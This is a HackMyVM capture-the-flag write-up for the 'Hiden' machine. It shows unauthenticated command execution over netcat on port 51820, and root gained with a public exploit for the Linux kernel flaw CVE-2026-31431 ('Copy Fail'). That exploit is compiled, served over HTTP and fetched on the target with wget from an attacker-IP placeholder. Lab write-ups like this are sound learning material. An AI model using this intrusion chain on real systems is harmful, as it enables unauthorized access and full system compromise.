---
title: "Hiden | HackMyVM Writeup"
date: 2026-12-15T16:30:37+05:30
description: "HackMyVM Hiden writeup covering unauthenticated remote shell access and Linux kernel privilege escalation using CVE-2026-31431."
summary: "Gained unauthenticated command execution through port 51820, obtained a shell as hidden, and exploited the Copy Fail kernel vulnerability to gain root access."
platform: "hackmyvm"
difficulty: "medium"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Hiden.png"
tags: ["linux", "network-enumeration", "arp-scan", "nmap", "unauthenticated-access", "netcat", "remote-shell", "linux-enumeration", "kernel-exploitation", "CVE-2026-31431", "copy-fail", "privilege-escalation", "root"]
skills: ["Network discovery", "Nmap scanning", "Service enumeration", "Netcat", "Remote command execution", "TTY shell upgrade", "Linux enumeration", "Kernel version identification", "Exploit compilation", "Linux kernel exploitation", "Privilege escalation"]
comments: false
draft: false
---

## Overview

<img width="680" height="429" alt="Hiden" src="/images/writeups/hackmyvm/Hiden.png" />

Hiden is a Linux machine on HackMyVM that focuses on unauthenticated remote shell access and Linux kernel privilege escalation. The initial access is obtained by connecting to an exposed service on port `51820`, which provides command execution as the `hidden` user. After enumerating the system and identifying the kernel version, the `Copy Fail` vulnerability (`CVE-2026-31431`) is exploited to obtain root privileges.

The attack chain moves from network discovery → unauthenticated shell on port `51820` → `hidden` user → `CVE-2026-31431` (Copy Fail) → root.

### Key Vulnerabilities

- Unauthenticated remote command execution through the exposed service on port `51820`.
- Linux kernel local privilege escalation using `CVE-2026-31431` (`Copy Fail`).

---

## 🔎 Network Discovery

###  Discovering Active Hosts

First, identify active devices on the local network using `arp-scan`.

```bash
sudo arp-scan --localnet
```

**Output:**

```text
$ sudo arp-scan  --localnet
Interface: eth0, type: EN10MB, MAC: 00:0c:29:8d:a8:e2, IPv4: 192.168.29.56
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)

192.168.29.1    d8:78:c9:99:bc:d9       (Unknown)
192.168.29.180  ca:df:ed:b9:e8:2c       (Unknown: locally administered)
192.168.29.205  00:f1:f3:f9:16:4e       (Unknown)
192.168.29.209  08:00:27:6b:4a:02       PCS Systemtechnik GmbH
```

The host `192.168.29.209` is identified as the target machine.

### Port Scanning

Now scan the target using `Nmap` to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.209
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.209 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 01:46 -0800
Nmap scan report for 192.168.29.209
Host is up (0.00083s latency).
Not shown: 65533 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 10.0p2 Debian 7+deb13u2 (protocol 2.0)
51820/tcp open  unknown
MAC Address: 08:00:27:6B:4A:02 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.88 seconds
```

We discovered two open ports:

- **22 – SSH:** Running OpenSSH.
- **51820 – Unknown:** Nmap could not identify the running service.

Since port `51820` is unknown, let's investigate it manually.

---

##  🔓  Initial Access – hidden

### Connecting to Port 51820

Use Netcat to connect to the unknown service.

```bash
nc 192.168.29.209 51820
```

After connecting, execute:

```text
$ nc 192.168.29.209 51820                           
id ; whoami ; hostname
uid=1000(hidden) gid=1000(hidden) groupes=1000(hidden),100(users)
hidden
cache
```

Surprisingly, the service provides direct command execution without requiring authentication.

We have obtained a remote shell as the `hidden` user.

## ✨ Upgrading the Shell to an Interactive TTY

The initial Netcat shell is limited, so upgrade it to a fully interactive TTY.

First, execute:

```
script /dev/null -c bash
```
Press: `Ctrl + Z`

Then:
```
stty raw -echo; fg
```
Reset the terminal:
```
reset xterm
```
Set the environment:
```
export TERM=xterm
export BASH=bash
```

Set the terminal size:
```
stty cols 160 rows 45
```

The shell is now upgraded to an interactive TTY.

---

## 🖥️ System Enumeration

### User Enumeration

Check the available users on the machine.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
hidden@cache:~$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
hidden:x:1000:1000:,,,:/home/hidden:/bin/bash
hidden@cache:~$ 
```

We can see that the machine has only two accounts with Bash login shells:

- `root`
- `hidden`

### Privilege Enumeration

Next, check the system for potential privilege-escalation opportunities.

The following enumeration commands can be used:

```bash
sudo -l
```

```bash
find / -type f -perm -4000 -print 2>/dev/null
```

```bash
getcap -r / 2>/dev/null
```

According to the enumeration , no useful privilege-escalation opportunity was identified through these checks.

### Kernel Enumeration

Check the Linux kernel version.

```bash
uname -a
```

**Output:**

```text
hidden@cache:~$ uname -a
Linux cache 6.12.74+deb13+1-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.74-2 (2026-03-08) x86_64 GNU/Linux
hidden@cache:~$
```

The machine is running kernel version:

```text
6.12.74+deb13+1-amd64
```

This leads us to investigate a Linux kernel vulnerability known as **CVE-2026-31431 (Copy Fail)**.

---

## 👑 Privilege Escalation – CVE-2026-31431 (Copy Fail)

### Understanding Copy Fail

`CVE-2026-31431`, also known as **`Copy Fail`**, is a Linux kernel local privilege-escalation vulnerability.

The vulnerability involves improper memory handling in the `algif_aead` cryptographic module.

Under vulnerable conditions, a local attacker can manipulate the Linux page cache and potentially modify protected files, leading to privilege escalation.

In this machine, we will use the Copy Fail exploit to attempt to obtain `root` privileges.

### Downloading the Exploit

On the attacker machine, download the exploit repository and extract it.

```bash
wget https://github.com/tgies/copy-fail-c/archive/refs/heads/main.zip && unzip main.zip
```

Move into the extracted directory & List the files:

```bash
cd copy-fail-c-main && ls
```

**Output:**

```text
CITATION.cff       exploit.c           LICENSE-LGPL
exploit-passwd.c   Makefile            payload.c
compat.h           nolibc              README.md
SECURITY.md        utils.c             utils.h
vulnerable.c
```

### Compiling the Exploit

Compile the exploit using the Makefile.

```bash
make
```

**Compilation output:**

```text
$ make
cc -O2 -Wall -Wextra -c utils.c -o utils.o
cc -nostdlib -static -Os -s -ffreestanding -fno-asynchronous-unwind-tables -fno-ident -fno-stack-protector -Inolibc -include compat.h -Wl,--build-id=none -fcf-protection=none -Wl,-N -Wl,-z,max-page-size=0x10 payload.c -o payload
/usr/bin/x86_64-linux-gnu-ld.bfd: warning: payload has a LOAD segment with RWX permissions
ld -r -b binary -o payload.o payload
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o exploit exploit.c utils.o payload.o
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o exploit-passwd exploit-passwd.c utils.o
/usr/bin/x86_64-linux-gnu-ld.bfd: /tmp/ccSDb5jv.o: in function `main':
exploit-passwd.c:(.text.startup+0x14): warning: Using 'getpwuid' in statically linked applications requires at runtime the shared libraries from the glibc version used for linking
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o vulnerable vulnerable.c utils.o
```

The compilation completes and generates the `exploit` binaries.

### Hosting the Exploit

Start a Python HTTP server from the directory containing the compiled `exploit` binary.

```bash
python3 -m http.server 8080
```

### Transferring the Exploit to the Target

On the target machine, navigate to `/tmp` and download the compiled binary.

```bash
cd /tmp
wget http://<ATTACKER-IP>:8080/exploit
```

Replace `<ATTACKER-IP>` with the attacker's actual IP address:


Make the exploit executable:

```bash
chmod +x exploit
```

The exploit is now ready to execute.

### Exploiting the Vulnerability

Run the exploit as the `hidden` user.

```bash
./exploit
```

**Output:**

```text
[+] target:    /usr/bin/su
[+] command:   sh -c 'su'
[+] payload:   712 bytes (178 iterations)
[+] page cache mutated; exec'ing target

root@cache:/tmp# id ; whoami ; hostname
uid=0(root) gid=0(root) groups=0(root),100(users),1000(hidden)
root
cache
```

The exploit successfully provides a root shell.

<badge color="success">Root access obtained</badge>

We have successfully escalated privileges from `hidden` to `root`.

---

## 🏁 Retrieving the Flags

Now that we have root access, retrieve both flags.

### User Flag

```bash
cat /home/hidden/user.txt
```

**Output:**

```text
root@cache:/# cat /home/hidden/user.txt 
c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f**********
```

### Root Flag

```bash
cat /root/root.txt
```

**Output:**

```text
root@cache:/# cat /root/root.txt 
0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c***********
```

---

##  Key Takeaways

- Use `arp-scan` to identify active hosts on a local network.
- Investigate unknown open ports manually when service detection cannot identify them.
- An unauthenticated remote shell can provide immediate access to a target system.
- Upgrade limited shells to interactive TTYs for easier enumeration.
- Always inspect the kernel version when investigating local privilege-escalation vulnerabilities.
- Verify kernel vulnerability applicability before selecting an exploit.
- Keep privilege-escalation tools and exploit binaries compatible with the target architecture and environment.

---


**Learn → Break → Defend → Repeat**
